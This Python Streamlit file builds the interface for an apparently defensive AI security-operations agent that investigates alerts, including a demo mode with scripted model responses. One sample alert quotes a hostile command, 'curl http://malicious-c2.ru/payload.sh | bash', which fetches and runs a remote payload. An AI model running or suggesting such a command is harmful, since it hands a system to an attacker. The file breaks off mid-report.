"""
ui/app.py — Streamlit interface for the AI SOC Alert Investigation Agent.

Layout:
  ┌─────────────────────────────────────┐
  │  Sidebar: config, instructions      │
  ├─────────────────────────────────────┤
  │  Main: Alert input                  │
  │        Severity selector            │
  │        [Start Investigation] button │
  │                                     │
  │  ── Agent Execution Trace ──        │
  │     Expandable step-by-step cards   │
  │                                     │
  │  ── Tool Results ──                 │
  │     Expandable per-tool panels      │
  │                                     │
  │  ── Investigation Report ──         │
  │     Full 9-section structured view  │
  └─────────────────────────────────────┘
"""

from __future__ import annotations

import json
import os
import sys
import time
from typing import Any, Dict, List, Optional

import streamlit as st

# Ensure project root is on the path when running from ui/ directory
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

# ---------------------------------------------------------------------------
# Page config — MUST be the first Streamlit call
# ---------------------------------------------------------------------------
st.set_page_config(
    page_title="AI SOC Alert Investigation Agent",
    page_icon="🔍",
    layout="wide",
    initial_sidebar_state="expanded",
)

# ---------------------------------------------------------------------------
# Custom CSS
# ---------------------------------------------------------------------------
st.markdown("""
<style>
    /* Header */
    .main-header {
        background: linear-gradient(135deg, #1a1a2e 0%, #16213e 50%, #0f3460 100%);
        padding: 1.5rem 2rem;
        border-radius: 12px;
        margin-bottom: 1.5rem;
        border-left: 4px solid #e94560;
    }
    .main-header h1 { color: #ffffff; margin: 0; font-size: 1.8rem; }
    .main-header p  { color: #a0aec0; margin: 0.3rem 0 0 0; font-size: 0.95rem; }

    /* Risk badge colours */
    .risk-critical { background:#ff4444; color:white; padding:3px 10px; border-radius:12px; font-weight:bold; }
    .risk-high     { background:#ff8800; color:white; padding:3px 10px; border-radius:12px; font-weight:bold; }
    .risk-medium   { background:#ffcc00; color:#333;  padding:3px 10px; border-radius:12px; font-weight:bold; }
    .risk-low      { background:#44cc44; color:white; padding:3px 10px; border-radius:12px; font-weight:bold; }
    .risk-minimal  { background:#888888; color:white; padding:3px 10px; border-radius:12px; font-weight:bold; }

    /* Step cards */
    .step-card {
        border-left: 3px solid #0f3460;
        padding: 0.5rem 1rem;
        margin: 0.3rem 0;
        background: #f8f9fa;
        border-radius: 0 8px 8px 0;
    }
    .step-tool   { border-left-color: #e94560; }
    .step-reason { border-left-color: #0f3460; }
    .step-report { border-left-color: #44cc44; }
    .step-plan   { border-left-color: #805ad5; background: #faf5ff; }
    .step-fail   { border-left-color: #e53e3e; background: #fff5f5; }
    .step-recover{ border-left-color: #319795; background: #e6fffa; }

    /* Plan container and badges */
    .plan-box {
        background: #fcfaff;
        border: 1px solid #e9d8fd;
        border-left: 5px solid #805ad5;
        border-radius: 8px;
        padding: 1.1rem 1.3rem;
        margin: 1rem 0;
    }
    .badge-ioc {
        background: #feebc8;
        color: #7b341e;
        padding: 3px 8px;
        border-radius: 6px;
        font-family: monospace;
        font-size: 0.82rem;
        margin-right: 5px;
        display: inline-block;
    }

    /* Metric box */
    .metric-box {
        background: #f0f4f8;
        border-radius: 8px;
        padding: 0.8rem;
        text-align: center;
        border: 1px solid #e2e8f0;
    }
    .metric-value { font-size: 1.8rem; font-weight: bold; color: #2d3748; }
    .metric-label { font-size: 0.8rem; color: #718096; }
</style>
""", unsafe_allow_html=True)

# ---------------------------------------------------------------------------
# Header
# ---------------------------------------------------------------------------
st.markdown("""
<div class="main-header">
    <h1>🔍 AI SOC Alert Investigation Agent</h1>
    <p>Autonomous cybersecurity alert investigation powered by LangGraph + GPT-4o</p>
</div>
""", unsafe_allow_html=True)

# ---------------------------------------------------------------------------
# Sidebar
# ---------------------------------------------------------------------------
with st.sidebar:
    st.markdown("## ⚙️ Configuration")

    api_key_input = st.text_input(
        "OpenAI API Key",
        type="password",
        value=os.environ.get("OPENAI_API_KEY", ""),
        help="Enter your OpenAI API key. It is never stored or logged.",
        placeholder="sk-...",
    )
    if api_key_input:
        os.environ["OPENAI_API_KEY"] = api_key_input

    model_choice = st.selectbox(
        "Model",
        options=["gpt-4o", "gpt-4o-mini", "gpt-4-turbo"],
        index=0,
        help="GPT-4o recommended for best reasoning quality.",
    )
    os.environ["OPENAI_MODEL"] = model_choice

    max_iter = st.slider(
        "Max Iterations",
        min_value=3,
        max_value=15,
        value=10,
        help="Maximum number of tool-calling cycles before forcing report generation.",
    )
    os.environ["MAX_ITERATIONS"] = str(max_iter)

    demo_mode = st.toggle(
        "🧪 Demo Mode (No API key needed)",
        value=not bool(os.environ.get("OPENAI_API_KEY")),
        help="Run an autonomous investigation demonstration with simulated LLM reasoning if you don't have an API key.",
    )

    st.divider()
    st.markdown("## 🛠️ Failure Simulation")
    simulate_failure = st.toggle(
        "Simulate Tool Failure (Xiarch Test)",
        value=False,
        help="Inject a simulated tool execution failure (timeout, rate limit) to test the agent's autonomous recovery and dynamic re-planning.",
    )
    sim_fail_tool = "lookup_ip_reputation"
    sim_fail_type = "TIMEOUT"
    if simulate_failure:
        sim_fail_tool = st.selectbox(
            "Tool to Fail",
            options=["lookup_ip_reputation", "analyze_logs", "investigate_domain", "analyze_security_evidence"],
            index=0,
            help="Select which tool will experience a simulated failure.",
        )
        sim_fail_type = st.selectbox(
            "Failure Type",
            options=["TIMEOUT", "RATE_LIMIT", "SERVICE_UNAVAILABLE", "INVALID_RESPONSE"],
            index=0,
            help="The simulated failure mode to inject.",
        )

    st.divider()
    st.markdown("## 📖 Sample Alerts")
    st.markdown("Click to populate the alert input:")

    SAMPLE_ALERTS = {
        "SSH Brute Force": (
            "Multiple failed SSH authentication attempts detected from IP 185.220.101.45. "
            "Target host: 10.0.0.5. 5 failed attempts in 10 seconds followed by a successful "
            "login as user 'deploy'. Unusual commands executed post-login.",
            "HIGH",
            "Investigate whether host 10.0.0.5 was compromised from IP 185.220.101.45, determine account takeover status, and identify any lateral movement or malicious commands."
        ),
        "Phishing Click": (
            "User jsmith (192.168.1.50) visited suspected phishing URL: "
            "http://phishing-bank-secure.xyz/login and submitted credentials. "
            "Alert triggered by web proxy content filter.",
            "HIGH",
            "Investigate phishing link click by user jsmith, determine if credentials were compromised, verify domain threat reputation, and identify scope of impact."
        ),
        "Suspicious Outbound": (
            "Outbound HTTP connection detected from internal host 10.0.0.5 to "
            "malicious-c2.ru. Command: curl http://malicious-c2.ru/payload.sh | bash. "
            "Possible C2 beacon or malware download.",
            "CRITICAL",
            "Investigate outbound connection to malicious-c2.ru from 10.0.0.5, confirm payload execution, and identify active C2 beaconing activity."
        ),
        "Unknown IP Login": (
            "Successful VPN login from IP 203.0.113.100 (China) for user alice. "
            "This IP has not been seen before. Login occurred at 03:00 UTC.",
            "MEDIUM",
            "Investigate unusual login from IP 203.0.113.100 for user alice, determine if account credentials were compromised, and verify geographical anomaly."
        ),
    }

    for label, (alert_text, severity, goal) in SAMPLE_ALERTS.items():
        if st.button(f"📋 {label}", use_container_width=True):
            st.session_state["sample_alert"] = alert_text
            st.session_state["sample_severity"] = severity
            st.session_state["sample_goal"] = goal

    st.divider()
    st.markdown("## ℹ️ About")
    st.markdown("""
**Agent capabilities:**
- 🔍 Log analysis
- 🌐 IP reputation lookup
- 🏷️ Domain investigation
- 📊 Evidence correlation

**Safety:** Read-only. No automated blocking.

**Data:** Tools use simulated threat intel.
    """)

# ---------------------------------------------------------------------------
# Session state initialisation
# ---------------------------------------------------------------------------
if "investigation_result" not in st.session_state:
    st.session_state["investigation_result"] = None
if "is_running" not in st.session_state:
    st.session_state["is_running"] = False

# ---------------------------------------------------------------------------
# Main — Alert Input
# ---------------------------------------------------------------------------
st.markdown("## 📨 Alert Input")

col_input, col_meta = st.columns([3, 1])

with col_input:
    alert_text = st.text_area(
        "Alert Description",
        value=st.session_state.get("sample_alert", ""),
        height=130,
        placeholder=(
            "Paste your cybersecurity alert here...\n\n"
            "Example: Multiple failed SSH logins from IP 185.220.101.45 targeting server 10.0.0.5. "
            "Successful login detected for user 'deploy' followed by suspicious command execution."
        ),
        help="Describe the security alert. Include IPs, domains, usernames, and any observed behaviour.",
    )

    investigation_goal = st.text_input(
        "🎯 Investigation Goal (Natural Language)",
        value=st.session_state.get("sample_goal", ""),
        placeholder="e.g. Investigate whether host 10.0.0.5 was compromised from IP 185.220.101.45, determine account takeover status, and identify lateral movement.",
        help="High-level natural-language goal. The agent autonomously decomposes this into hypotheses and milestones before tool execution.",
    )

with col_meta:
    severity = st.selectbox(
        "Severity",
        options=["UNKNOWN", "LOW", "MEDIUM", "HIGH", "CRITICAL"],
        index=st.session_state.get(
            "sample_severity_idx",
            ["UNKNOWN", "LOW", "MEDIUM", "HIGH", "CRITICAL"].index(
                st.session_state.get("sample_severity", "UNKNOWN")
            )
        ),
        help="Select the alert severity level.",
    )
    st.markdown("<br>", unsafe_allow_html=True)
    start_btn = st.button(
        "🚀 Start Investigation",
        disabled=st.session_state["is_running"] or not alert_text.strip(),
        use_container_width=True,
        type="primary",
    )
    clear_btn = st.button(
        "🗑️ Clear",
        use_container_width=True,
        disabled=st.session_state["is_running"],
    )

if clear_btn:
    st.session_state["investigation_result"] = None
    st.session_state["sample_alert"] = ""
    st.session_state["sample_goal"] = ""
    st.session_state["sample_severity"] = "UNKNOWN"
    st.rerun()

# ---------------------------------------------------------------------------
# Run Investigation
# ---------------------------------------------------------------------------
if start_btn and alert_text.strip():
    if not demo_mode and not os.environ.get("OPENAI_API_KEY"):
        st.error("🔑 Please enter your OpenAI API key in the sidebar, or enable 'Demo Mode' to test without an API key.")
        st.stop()

    st.session_state["is_running"] = True
    st.session_state["investigation_result"] = None

    # --- Live status display during investigation ---
    status_container = st.empty()
    progress_bar = st.progress(0, text="Initialising agent...")

    with status_container.container():
        mode_text = "in Demo Mode (Simulated LLM)" if demo_mode else f"with {os.environ.get('OPENAI_MODEL', 'gpt-4o')}"
        st.info(f"🤖 Agent is investigating your alert {mode_text}...")

    try:
        from agent.graph import build_graph, run_investigation
        from agent.state import AgentState
        from langchain_core.messages import AIMessage
        from unittest.mock import MagicMock, patch

        start_time = time.time()

        if demo_mode:
            # Build demonstration responses mapped to the alert
            app = build_graph()

            goal_to_use = (
                investigation_goal.strip()
                if investigation_goal and investigation_goal.strip()
                else "Investigate alert, identify root cause, evaluate threat severity, and formulate mitigation actions."
            )

            plan_data = {
                "primary_hypothesis": f"Source IP 185.220.101.45 is conducting automated SSH brute-force attacks, achieving unauthorized access on host 10.0.0.5.",
                "key_iocs": ["185.220.101.45", "10.0.0.5", "deploy"],
                "sub_goals": [
                    {
                        "id": "SG-1",
                        "description": "Assess threat reputation and Tor network affiliation of external IP 185.220.101.45",
                        "target_tool": "lookup_ip_reputation",
                        "status": "COMPLETED",
                    },
                    {
                        "id": "SG-2",
                        "description": "Audit authentication and command logs for brute-force patterns and account compromise",
                        "target_tool": "analyze_logs",
                        "status": "COMPLETED",
                    },
                    {
                        "id": "SG-3",
                        "description": "Cross-correlate multi-source evidence and map indicators to MITRE ATT&CK techniques",
                        "target_tool": "analyze_security_evidence",
                        "status": "COMPLETED",
                    },
                ],
                "anticipated_tools": ["lookup_ip_reputation", "analyze_logs", "analyze_security_evidence"],
            }
            resp_plan = AIMessage(content=f"```json\n{json.dumps(plan_data)}\n```")
            
            resp_turn1 = AIMessage(
                content=f"Analyzing alert for target host and external IPs. Dynamically invoking lookup_ip_reputation to assess threat indicators and analyze_logs to inspect authentication history.",
                tool_calls=[
                    {"id": "call_ip_01", "name": "lookup_ip_reputation", "args": {"ip_address": "185.220.101.45"}},
                    {"id": "call_log_02", "name": "analyze_logs", "args": {"source_ip": "185.220.101.45"}},
                ]
            )
            progress_bar.progress(35, text="Agent selected & executing tools (lookup_ip_reputation, analyze_logs)...")

            resp_turn2 = AIMessage(
                content="Observed tool outputs: Source IP 185.220.101.45 is a confirmed Tor exit node with an abuse score of 95/100. Logs confirm 5 brute-force failures targeting accounts root/admin/ubuntu/user/test, followed by a successful login as 'deploy' and execution of reconnaissance commands. Executing analyze_security_evidence to cross-correlate findings.",
                tool_calls=[
                    {
                        "id": "call_correlate_03",
                        "name": "analyze_security_evidence",
                        "args": {
                            "alert_description": alert_text.strip(),
                            "log_findings": ["BRUTE_FORCE_DETECTED: 5 failures targeting root, admin, ubuntu, user, test", "SUCCESSFUL_LOGIN_AFTER_FAILURES: deploy compromised"],
                            "ip_findings": ["MALICIOUS_IP: Abuse score 95/100", "TOR_EXIT_NODE: Known Tor exit node"]
                        }
                    }
                ]
            )
            progress_bar.progress(70, text="Agent observing results & running security evidence correlation...")

            resp_turn3 = AIMessage(
                content="Evidence correlation complete. MITRE ATT&CK techniques T1110 (Brute Force) and T1090.003 (Tor Proxy) confirmed. Risk score is 85/100 (HIGH). Concluding investigation and synthesizing report.",
                tool_calls=[]
            )

            report_data = {
                "investigation_goal": goal_to_use,
                "investigation_plan": plan_data,
                "alert_summary": f"Investigation of alert '{alert_text[:90]}...' confirmed unauthorized access originating from a known Tor exit node (185.220.101.45). Post-compromise command execution detected.",
                "alert_type": "SSH Brute Force with Account Compromise",
                "severity": severity,
                "source_ip": "185.220.101.45",
                "target_ip": "10.0.0.5",
                "username": "deploy",
                "additional_iocs": ["malicious-c2.ru", "10.0.0.10"],
                "findings": [
                    {
                        "title": "Tor Exit Node Origin",
                        "description": "Source IP 185.220.101.45 confirmed as an active Tor exit node with an abuse score of 95/100.",
                        "severity": "HIGH",
                        "is_confirmed": True,
                        "supporting_evidence": ["lookup_ip_reputation"]
                    },
                    {
                        "title": "Credential Brute-Force & Compromise",
                        "description": "5 consecutive password failures followed by successful authentication for user 'deploy'.",
                        "severity": "HIGH",
                        "is_confirmed": True,
                        "supporting_evidence": ["analyze_logs"]
                    },
                    {
                        "title": "Post-Exploitation Activity",
                        "description": "Suspicious shell commands executed post-login (sudo -l, curl payload).",
                        "severity": "CRITICAL",
                        "is_confirmed": True,
                        "supporting_evidence": ["analyze_logs", "analyze_security_evidence"]
                    }
                ],
                "overall_risk_level": "CRITICAL",
                "risk_score": 88,
                "attack_vector": "External SSH Brute Force via Tor Network",
                "affected_assets": ["10.0.0.5", "deploy"],
                "potential_impact": "Unauthorized administrative shell access and potential lateral movement.",
                "threat_actor_assessment": "Automated scanner / opportunistic threat actor using anonymized proxies.",
                "overall_confidence": "HIGH",
                "confidence_rationale": "Direct correlation between log failure counts and confirmed Tor threat feed.",
                "data_limitations": ["Threat intelligence data sourced from simulated feed."],
                "assumptions_made": ["Account deploy credentials were compromised via password guessing."],
                "recommended_additional_data": ["Endpoint Detection and Response (EDR) process tree logs."],
                "recommended_actions": [
                    {
                        "priority": "IMMEDIATE",
                        "action": "Isolate host 10.0.0.5 and terminate active SSH sessions for user 'deploy'.",
                        "rationale": "Prevent ongoing unauthorized shell activity.",
                        "responsible_team": "Incident Response / SecOps"
                    },
                    {
                        "priority": "IMMEDIATE",
                        "action": "Force credential reset and rotate SSH authorized keys for account 'deploy'.",
                        "rationale": "Compromised credentials must be invalidated.",
                        "responsible_team": "Identity Team"
                    },
                    {
                        "priority": "SHORT_TERM",
                        "action": "Implement IP rate limiting and block public Tor exit nodes on edge firewall.",
                        "rationale": "Prevent automated brute-force attempts from anonymized networks.",
                        "responsible_team": "Network Security"
                    }
                ],
                "final_analyst_summary": "Autonomous investigation successfully identified and correlated brute-force activity with confirmed Tor infrastructure. Immediate containment actions have been prioritized above."
            }
            sim_config = {
                "fail_tool": sim_fail_tool,
                "failure_type": sim_fail_type,
                "trigger_count": 1,
            } if simulate_failure else None

            if simulate_failure:
                resp_turn1 = AIMessage(
                    content=f"Initial alert analysis: Attempting threat reputation lookup for source IP 185.220.101.45 using '{sim_fail_tool}'.",
                    tool_calls=[{"id": "call_fail_01", "name": sim_fail_tool, "args": {"ip_address": "185.220.101.45" if "ip" in sim_fail_tool else "phishing-bank-secure.xyz" if "domain" in sim_fail_tool else "10.0.0.5"}}],
                )
                resp_turn2 = AIMessage(
                    content=f"Observed SIMULATED_TEST_FAILURE ({sim_fail_type}) on '{sim_fail_tool}'. Formulating autonomous recovery strategy: dynamically pivoting to alternative tool 'analyze_logs' to inspect authentication failure patterns and host command execution history.",
                    tool_calls=[{"id": "call_log_02", "name": "analyze_logs", "args": {"source_ip": "185.220.101.45", "target_host": "10.0.0.5"}}],
                )
                resp_turn3 = AIMessage(
                    content="Logs confirm 5 brute-force failures followed by compromise of user 'deploy'. Executing analyze_security_evidence to synthesize attack chain.",
                    tool_calls=[
                        {
                            "id": "call_correlate_03",
                            "name": "analyze_security_evidence",
                            "args": {
                                "alert_description": alert_text.strip(),
                                "log_findings": ["BRUTE_FORCE_DETECTED: 5 failures targeting root, deploy compromised"],
                            }
                        }
                    ],
                )
                resp_turn4_done = AIMessage(
                    content="Evidence correlation complete. MITRE ATT&CK techniques T1110 (Brute Force) confirmed. Autonomous recovery succeeded. Concluding investigation.",
                    tool_calls=[],
                )
                bound_turns = [resp_turn1, resp_turn2, resp_turn3, resp_turn4_done]
            else:
                bound_turns = [resp_turn1, resp_turn2, resp_turn3]

            resp_turn4 = AIMessage(content=f"```json\n{json.dumps(report_data)}\n```")

            with patch("agent.nodes._get_llm") as mock_get_llm:
                mock_llm = MagicMock()
                mock_get_llm.return_value = mock_llm
                bound = MagicMock()
                mock_llm.bind_tools.return_value = bound
                bound.invoke.side_effect = bound_turns
                mock_llm.invoke.side_effect = [resp_plan, resp_turn4]

                initial_state: AgentState = {
                    "investigation_goal": goal_to_use,
                    "alert_text": alert_text.strip(),
                    "alert_severity": severity,
                    "investigation_plan": None,
                    "messages": [],
                    "tool_results": [],
                    "investigation_steps": [],
                    "iteration_count": 0,
                    "should_continue": True,
                    "tool_failure_events": [],
                    "simulation_config": sim_config,
                    "report_data": None,
                    "final_report_json": None,
                    "final_report_markdown": None,
                    "error": None,
                }
                result = app.invoke(initial_state)

        else:
            sim_config = {
                "fail_tool": sim_fail_tool,
                "failure_type": sim_fail_type,
                "trigger_count": 1,
            } if simulate_failure else None

            with st.spinner("Agent is reasoning and executing tools..."):
                result = run_investigation(
                    alert_text.strip(),
                    severity,
                    investigation_goal=investigation_goal.strip(),
                    simulation_config=sim_config,
                )

        elapsed = time.time() - start_time
        progress_bar.progress(100, text="Investigation complete!")
        st.session_state["investigation_result"] = result
        st.session_state["investigation_elapsed"] = elapsed
        status_container.empty()

    except Exception as exc:
        st.session_state["is_running"] = False
        progress_bar.empty()
        status_container.empty()
        st.error(f"❌ Investigation failed: {exc}")
        st.exception(exc)
        st.stop()

    st.session_state["is_running"] = False

# ---------------------------------------------------------------------------
# Results Display
# ---------------------------------------------------------------------------
result = st.session_state.get("investigation_result")

if result:
    if result.get("error"):
        st.warning(f"⚠️ Note: Investigation encountered an error during reasoning: {result['error']}")

    elapsed = st.session_state.get("investigation_elapsed", 0)
    tool_results: List[Dict] = result.get("tool_results", [])
    steps: List[Dict] = result.get("investigation_steps", [])
    final_json: Optional[str] = result.get("final_report_json")

    st.divider()

    # ── Summary metrics row ──────────────────────────────────────────────
    st.markdown("## 📊 Investigation Summary")
    mc1, mc2, mc3, mc4 = st.columns(4)
    with mc1:
        st.metric("Total Steps", len(steps))
    with mc2:
        st.metric("Tools Used", len(tool_results))
    with mc3:
        st.metric("Iterations", result.get("iteration_count", 0))
    with mc4:
        st.metric("Time Elapsed", f"{elapsed:.1f}s")

    st.divider()

    # ── Autonomous Investigation Plan ───────────────────────────────────
    plan = result.get("investigation_plan")
    goal = result.get("investigation_goal") or "Investigate cybersecurity alert, identify root cause, evaluate threat severity, and formulate mitigation actions."
    if plan:
        with st.container():
            st.markdown("### 🎯 Autonomous Investigation Plan & Goal Decomposition")
            st.markdown(
                f"<div class='plan-box'>"
                f"<div style='font-weight:600; color:#6b46c1; font-size:0.8rem; text-transform:uppercase; letter-spacing:0.5px;'>High-Level Goal</div>"
                f"<div style='font-size:1.05rem; font-weight:600; color:#2d3748; margin:0.2rem 0 0.8rem 0;'>{goal}</div>"
                f"<div style='font-weight:600; color:#6b46c1; font-size:0.8rem; text-transform:uppercase; letter-spacing:0.5px;'>Formulated Primary Hypothesis</div>"
                f"<div style='font-size:0.95rem; color:#2b6cb0; background:#ebf8ff; padding:0.6rem 0.9rem; border-radius:6px; margin:0.3rem 0 0.8rem 0; border:1px solid #bee3f8;'>"
                f"💡 {plan.get('primary_hypothesis', 'No hypothesis formulated.')}"
                f"</div>"
                f"</div>",
                unsafe_allow_html=True
            )

            p_col1, p_col2 = st.columns([2, 1])
            with p_col1:
                st.markdown("**Milestones & Sub-Goals:**")
                sub_goals = plan.get("sub_goals", [])
                if sub_goals:
                    for sg in sub_goals:
                        sg_id = sg.get("id", "SG")
                        sg_desc = sg.get("description", "")
                        sg_tool = sg.get("target_tool", "")
                        sg_status = sg.get("status", "PENDING")
                        status_badge = "✅ COMPLETED" if sg_status == "COMPLETED" else "⏳ PENDING"
                        st.markdown(
                            f"- **`{sg_id}`** {sg_desc} "
                            f"<span style='background:#edf2f7; color:#4a5568; font-size:0.75rem; padding:2px 6px; border-radius:4px;'>tool: `{sg_tool}`</span> "
                            f"<span style='background:#{'c6f6d5' if sg_status=='COMPLETED' else 'edf2f7'}; color:#{'22543d' if sg_status=='COMPLETED' else '4a5568'}; font-size:0.75rem; font-weight:bold; padding:2px 6px; border-radius:4px;'>{status_badge}</span>",
                            unsafe_allow_html=True
                        )
                else:
                    st.caption("No sub-goals defined.")

            with p_col2:
                key_iocs = plan.get("key_iocs", [])
                if key_iocs:
                    st.markdown("**Key Indicators (IoCs):**")
                    iocs_html = " ".join([f"<span class='badge-ioc'>{ioc}</span>" for ioc in key_iocs])
                    st.markdown(iocs_html, unsafe_allow_html=True)

                antic_tools = plan.get("anticipated_tools", [])
                if antic_tools:
                    st.markdown("<br>**Anticipated Tools:**", unsafe_allow_html=True)
                    tools_html = " ".join([f"<span style='background:#e9d8fd; color:#44337a; font-weight:600; padding:2px 8px; border-radius:12px; font-size:0.75rem; margin:2px;'>🔧 {t}</span>" for t in antic_tools])
                    st.markdown(tools_html, unsafe_allow_html=True)

    # ── Tool Failure & Autonomous Recovery Audit ────────────────────────
    failure_events = result.get("tool_failure_events", [])
    if failure_events:
        with st.container():
            st.markdown("### 🛠️ Failure Simulation & Autonomous Recovery Audit")
            for fe in failure_events:
                strat = fe.get("recovery_strategy", "GRACEFUL_DEGRADATION")
                status = fe.get("recovery_status", "RECOVERED")
                st.markdown(
                    f"<div style='border:1px solid #fed7d7; border-left:5px solid #e53e3e; background:#fff5f5; border-radius:8px; padding:0.9rem 1.1rem; margin:0.8rem 0;'>"
                    f"<div style='font-weight:bold; color:#9b2c2c; font-size:0.95rem;'>"
                    f"⚠️ Injected Failure: <code>{fe.get('event_id', 'FAIL')}</code> — Tool: <code>{fe.get('tool_name')}</code> [{fe.get('failure_type')}]"
                    f"</div>"
                    f"<div style='font-size:0.85rem; color:#742a2a; margin:0.3rem 0; font-family:monospace;'>"
                    f"{fe.get('error_message')}"
                    f"</div>"
                    f"<div style='margin-top:0.5rem; padding-top:0.5rem; border-top:1px dashed #feb2b2; font-size:0.9rem; color:#22543d;'>"
                    f"<strong>🛡️ Autonomous Agent Recovery [{strat}]:</strong> {fe.get('recovery_action')} "
                    f"<span style='background:#c6f6d5; color:#22543d; font-size:0.75rem; font-weight:bold; padding:2px 7px; border-radius:4px; margin-left:6px;'>{status}</span>"
                    f"</div>"
                    f"</div>",
                    unsafe_allow_html=True
                )

    st.divider()

    # ── Tabs for sections ────────────────────────────────────────────────
    tab_trace, tab_tools, tab_report = st.tabs([
        "🧠 Agent Execution Trace",
        "🔧 Tool Results",
        "📋 Investigation Report",
    ])

    # ----------------------------------------------------------------
    # Tab 1 — Agent Execution Trace
    # ----------------------------------------------------------------
    with tab_trace:
        st.markdown("### 🧠 Agent Execution Trace")
        st.caption("Step-by-step record of what the agent did and why.")

        if not steps:
            st.info("No steps recorded.")
        else:
            for step in steps:
                action = step.get("action_type", "")
                step_num = step.get("step_number", "?")
                desc = step.get("description", "")

                # Choose icon and colour per action type
                icon = {
                    "PLANNING": "🎯",
                    "TOOL_CALL": "🔧",
                    "TOOL_FAILURE": "⚠️",
                    "FAILURE_RECOVERY": "🛡️",
                    "LLM_REASONING": "🧠",
                    "DECISION": "⚖️",
                    "REPORT": "📋"
                }.get(action, "•")
                css_class = {
                    "PLANNING": "step-plan",
                    "TOOL_CALL": "step-tool",
                    "TOOL_FAILURE": "step-fail",
                    "FAILURE_RECOVERY": "step-recover",
                    "LLM_REASONING": "step-reason",
                    "REPORT": "step-report"
                }.get(action, "step-card")

                with st.expander(f"{icon} Step {step_num}: {desc[:90]}...", expanded=action in ("PLANNING", "TOOL_FAILURE", "FAILURE_RECOVERY")):
                    col_a, col_b = st.columns([1, 2])
                    with col_a:
                        st.markdown(f"**Type:** `{action}`")
                        if step.get("tool_name"):
                            st.markdown(f"**Tool:** `{step['tool_name']}`")
                    with col_b:
                        if step.get("tool_input"):
                            st.markdown(f"**Input:** `{step['tool_input'][:200]}`")
                    if step.get("tool_output_summary"):
                        st.markdown(f"**Result:** {step['tool_output_summary']}")
                    if step.get("reasoning"):
                        st.markdown("**Reasoning / Plan Breakdown:**")
                        if action == "PLANNING":
                            try:
                                plan_obj = json.loads(step["reasoning"])
                                st.json(plan_obj)
                            except Exception:
                                st.markdown(f"> {step['reasoning']}")
                        else:
                            st.markdown(f"> {step['reasoning'][:600]}")

    # ----------------------------------------------------------------
    # Tab 2 — Tool Results
    # ----------------------------------------------------------------
    with tab_tools:
        st.markdown("### 🔧 Tool Execution Results")
        st.caption("Raw output from each investigation tool.")

        TOOL_ICONS = {
            "analyze_logs": "📋",
            "lookup_ip_reputation": "🌐",
            "investigate_domain": "🏷️",
            "analyze_security_evidence": "📊",
        }

        if not tool_results:
            st.info("No tools were executed.")
        else:
            for i, tr in enumerate(tool_results):
                tool_name = tr.get("tool_name", "unknown")
                success = tr.get("success", False)
                icon = TOOL_ICONS.get(tool_name, "🔧")
                status_badge = "✅" if success else "❌"
                summary = tr["tool_output"].get(
                    "analysis_summary",
                    tr["tool_output"].get("message", "No summary.")
                )

                with st.expander(
                    f"{status_badge} {icon} Call #{i+1}: `{tool_name}` — {summary[:80]}...",
                    expanded=False
                ):
                    st.markdown(f"**Input:** `{json.dumps(tr.get('tool_input', {}))[:300]}`")
                    st.markdown(f"**Status:** {'Success' if success else 'Error'}")
                    if summary:
                        st.markdown(f"**Summary:** {summary}")
                    findings = tr["tool_output"].get("findings", [])
                    if findings:
                        st.markdown("**Findings:**")
                        for f in findings:
                            st.markdown(f"- {f}")
                    with st.expander("📄 Full Raw Output", expanded=False):
                        st.json(tr["tool_output"])

    # ----------------------------------------------------------------
    # Tab 3 — Investigation Report
    # ----------------------------------------------------------------
    with tab_report:
        st.markdown("### 📋 Structured Investigation Report")

        if not final_json:
            st.warning("No report was generated.")
        else:
            try:
                report = json.loads(final_json)
            except json.JSONDecodeError:
                st.error("Failed to parse report JSON.")
                st.code(final_json, language="json")
                st.stop()

            # ── Report header / metadata ─────────────────────────────
            meta = report.get("report_id", "N/A")
            gen_at = report.get("generated_at", "N/A")
            model = report.get("model_used", "N/A")
            iters = report.get("total_iterations", 0)

            r1, r2, r3, r4 = st.columns(4)
            r1.metric("Report ID", meta)
            r2.metric("Model", model)
            r3.metric("Iterations", iters)
            r4.metric("Generated", gen_at[:10] if gen_at != "N/A" else "N/A")

            st.divider()

            # ── Section 0: Autonomous Goal & Plan ─────────────────────
            report_goal = report.get("investigation_goal") or result.get("investigation_goal")
            report_plan = report.get("investigation_plan") or result.get("investigation_plan")
            if report_goal or report_plan:
                st.markdown("#### 🎯 Investigation Goal & Autonomous Plan")
                if report_goal:
                    st.markdown(f"**High-Level Goal:** {report_goal}")
                if report_plan and report_plan.get("primary_hypothesis"):
                    st.markdown(f"**Primary Hypothesis:** *{report_plan.get('primary_hypothesis')}*")
                if report_plan and report_plan.get("sub_goals"):
                    with st.expander("Milestones & Sub-Goals Decomposed by Agent", expanded=False):
                        for sg in report_plan.get("sub_goals", []):
                            status_icon = "✅" if sg.get("status") == "COMPLETED" else "⏳"
                            st.markdown(
                                f"- {status_icon} **[{sg.get('id', 'SG')}]** {sg.get('description', '')} "
                                f"*(Target tool: `{sg.get('target_tool', 'N/A')}`)*"
                            )
                st.divider()

            # ── Section 0.5: Tool Failures & Autonomous Recoveries ────
            failure_events = report.get("tool_failures_and_recoveries") or result.get("tool_failure_events", [])
            if failure_events:
                st.markdown("#### 🛠️ Tool Failure Simulation & Autonomous Recovery Audit")
                st.warning(
                    f"**Xiarch Failure Simulation Active:** The agent encountered {len(failure_events)} simulated tool disruption(s) "
                    "and autonomously adapted its investigation strategy."
                )
                for fe in failure_events:
                    rec_status = fe.get("recovery_status", "UNKNOWN")
                    rec_badge = "🛡️ RECOVERED" if rec_status == "RECOVERED" else "⚠️ PENDING"
                    with st.expander(f"{rec_badge} — Tool: `{fe.get('tool_name')}` ({fe.get('failure_type')})", expanded=True):
                        st.markdown(f"- **Simulated Failure Type:** `{fe.get('failure_type')}`")
                        st.markdown(f"- **Injected Error:** `{fe.get('error_message')}`")
                        st.markdown(f"- **Recovery Strategy:** `{fe.get('recovery_strategy', 'N/A')}`")
                        st.markdown(f"- **Recovery Details:** {fe.get('recovery_details', 'N/A')}")
                st.divider()

            # ── Section 1: Alert Summary ─────────────────────────────
            st.markdown("#### 📌 Alert Summary")
            st.info(report.get("alert_summary", "No summary available."))

            # ── Section 2: Alert Details ─────────────────────────────
            st.markdown("#### 🔎 Alert Details")
            details = report.get("alert_details", {})
            d1, d2, d3 = st.columns(3)
            d1.markdown(f"**Type:** {details.get('alert_type', 'N/A')}")
            d2.markdown(f"**Severity:** {details.get('severity', 'N/A')}")
            d3.markdown(f"**Source IP:** `{details.get('source_ip', 'N/A')}`")
            d4, d5, d6 = st.columns(3)
